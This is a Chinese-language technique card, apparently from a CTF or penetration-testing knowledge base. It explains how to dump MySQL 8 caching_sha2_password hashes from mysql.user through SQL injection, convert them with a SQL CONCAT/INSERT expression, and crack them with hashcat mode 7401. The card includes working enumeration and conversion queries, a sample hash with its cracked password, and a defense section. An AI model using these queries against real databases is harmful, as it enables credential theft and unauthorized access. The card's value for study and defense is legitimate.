---
id: web-generic-sqli-mysql8-caching-sha2-authentication-string-hashcat
title: MySQL 8 口令哈希提取与格式转换：SQL 把 mysql.user.authentication_string 拼成 $mysql$A$0005*<salt>*<hash> 后 hashcat -m 7401 爆破
type: scenario
domain: web
path: web/generic/sqli
technique: mysql8-caching-sha2-auth-string-hashcat-convert
tags:
- web
- sqli
- mysql8
- caching-sha2-password
- credential-cracking
- hashcat
- post-exploitation
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1038
  verified_at: '2026-12-10T10:34:34+08:00'
  notes: 已对照原文与全部19图核对；authentication_string的$A$格式、SQL CONCAT/LPAD/conv/INSERT转$mysql$A$0005*salt*hash、hashcat -m 7401 --username爆破得flag{...}与原文一致；转换表达式按样本验算（第41位插入*对应20字节salt）成立
url: /docs/web/generic/sqli/web-generic-sqli-mysql8-caching-sha2-authentication-string-hashcat/
draft: false
kb_aliases:
- MySQL 8 哈希爆破
- caching_sha2_password 提取
- authentication_string 转 hashcat
- hashcat 7401
- mysql.user 口令离线爆破
- Limited 3
---

## 一句话结论

拿到可查询 `mysql.user` 的 SQL 注入（或数据库只读权限）后，MySQL 8 的 `authentication_string` 是 `$A$<迭代次数>$<salt><hash>` 形式的 caching_sha2_password 摘要，不能直接喂给 hashcat；用一条 SQL 把它拼成 hashcat 识别的 `$mysql$A$0005*<salthex>*<hashhex>`（`CONCAT('$mysql', substring(...,1,3), LPAD(conv(substring(...,4,3),16,10),4,0), '*', INSERT(HEX(SUBSTR(...,8)),41,0,'*'))`），再 `hashcat -m 7401 -a 0 --username hash.txt rockyou.txt` 离线爆破即可还原口令（原文 13 位口令在 rockyou 中，命中 `maricrissarah`）。

## 原理

- **MySQL 8 默认认证插件**：`caching_sha2_password` 在 `mysql.user.authentication_string` 中保存 `$A$` 前缀的摘要：迭代次数（3 位十六进制，如 `005`）、20 字节 salt 与 32 字节 SHA-256 派生 hash 以文本/十六进制形式拼接，形如 `$A$005$<salt><hash>`。它不是明文、也不是 mysql_native_password 的 `*HEX40`，不同插件/版本的哈希格式不同，工具识别也各异。
- **为什么要转换**：hashcat 对原始 `$A$005$...` 字符串不识别（原文遇到报错），需要按工具要求的格式提供迭代次数（十进制、4 位补零）、salt 与 hash 分隔。SQL 表达式完成三件事：
  - `substring(authentication_string,1,3)` 取算法前缀 `$A$`；
  - `LPAD(conv(substring(authentication_string,4,3),16,10),4,0)` 把 3 位十六进制迭代次数（`005`）转十进制（5）并补成 `0005`；
  - `INSERT(HEX(SUBSTR(authentication_string,8)),41,0,'*')` 把 salt/hash 的十六进制在第 41 个字符处插入 `*` 分隔（20 字节 salt = 40 个 hex 字符，后面是 hash）。
- **最终格式**：`$mysql$A$0005*<40hex salt>*<hashhex>`，配合用户名保存为 `user:hash`，`-m 7401` 为对应 MySQL `$A$` 格式；`--username` 让 hashcat 识别 `user:` 前缀。爆破成功得到明文口令，按题目要求包成 flag（`flag{...}`）。
- **依赖与边界**：需要能 SELECT `mysql.user`（普通应用账号通常无权，注入点的数据库账号权限决定可行性）；若目标为 MariaDB 或 mysql_native_password（`*`+SHA1），应换对应模式（如 300）；口令不在字典/规则范围内时爆破失败；离线爆破耗时取决于字典与硬件。

## 触发条件

- MySQL >= 8.0（caching_sha2_password 默认）或显式使用该插件的账号；存在 SQL 注入/数据库账号可读 `mysql.user`。
- `authentication_string` 非空且不是 `INVALIDSALTANDPASSWORD` 一类占位（原文过滤该值）。
- 目标口令在可用字典（rockyou）或规则覆盖范围内；允许离线爆破。
- 仅授权测试/CTF。

## 利用步骤

1. 枚举用户：`SELECT group_concat(user) FROM mysql.user`，确认目标用户名（如 `flag`）。
2. 枚举列名（如 `authentication_string`）或直接查询目标摘要；对 MySQL 8 输出形如 `$A$005$...`。
3. 用转换表达式生成 hashcat 格式：
   `SELECT CONCAT('$mysql', substring(authentication_string,1,3), LPAD(conv(substring(authentication_string,4,3),16,10),4,0), '*', INSERT(HEX(SUBSTR(authentication_string,8)),41,0,'*')) AS hash FROM mysql.user WHERE user='flag' AND authentication_string NOT LIKE '%INVALIDSALTANDPASSWORD%';`
4. 保存为 `user:$mysql$A$0005*...*...` 到 hash.txt；运行 `hashcat -m 7401 -a 0 --username hash.txt rockyou.txt`（可加规则）。
5. 得到明文口令后按题目要求包装提交/登录验证。

## PoC

```sql
-- 1) 用户与列
SELECT/**/group_concat(user)/**/FROM/**/mysql.user;
SELECT/**/group_concat(column_name)/**/FROM/**/information_schema.columns/**/WHERE/**/table_name='user';

-- 2) 直接取摘要（MySQL 8 caching_sha2_password）
SELECT/**/group_concat(authentication_string)/**/FROM/**/mysql.user/**/WHERE/**/user='flag';

-- 3) 转 hashcat 格式
SELECT CONCAT('$mysql',substring(authentication_string,1,3),
  LPAD(conv(substring(authentication_string,4,3),16,10),4,0),'*',
  INSERT(HEX(SUBSTR(authentication_string,8)),41,0,'*')) AS hash
FROM mysql.user WHERE user='flag'
AND authentication_string NOT LIKE '%INVALIDSALTANDPASSWORD%';
```

```text
# hash.txt
flag:$mysql$A$0005*766E4F5E5D03106A4C027233476433535C4B5E20*3865726464724C6E39747276424F484B6B63742E37307966474C58742F4466634E58767371592F70325044

hashcat -m 7401 -a 0 --username hash.txt rockyou.txt
# 命中：flag{...}
```

摘要为原文样本值；实际目标需重新导出。转换表达式的字段位置按本样本格式，换 MySQL 小版本/插件需核对格式。

## 变体与关联

- 变体：`mysql_native_password`（`*` + 40 位大写 hex SHA1，hashcat 模式 300）、`sha256_password`（模式 7400 系）格式不同；MariaDB 的 `mysql_native_password`/ed25519 也各有工具模式，需按 `plugin` 列选择。
- 关联：SQL 注入后读 `mysql.user` 的利用面（本卡是凭据离线爆破步骤）；与 [[web-generic-sqli-getlock-web-session-layout-waf-bypass]] 等利用 `PROCESSLIST`/系统表的卡同属数据库元数据/凭据收集。
- 边界：应用账号通常无 `mysql.user` 读权限；若只能读业务表，则需要先找 DBA/高权注入点或用其它凭据泄露手段。

## 检测与防御

- 权限：应用数据库账号最小权限，禁止 SELECT `mysql.*`/`information_schema` 之外的系统表（如可行）；不同业务分库分账号。
- 监控：审计对 `mysql.user`、`information_schema.columns` 的异常查询；注入特征（UNION 读系统表、group_concat 大量输出）告警。
- 口令：使用强随机口令（避免 rockyou 命中），启用口令策略与 MFA（管理面）；泄露后立即轮换并排查横向使用。
- 检测面：数据库连接来源与查询语句基线；大批量系统表枚举。
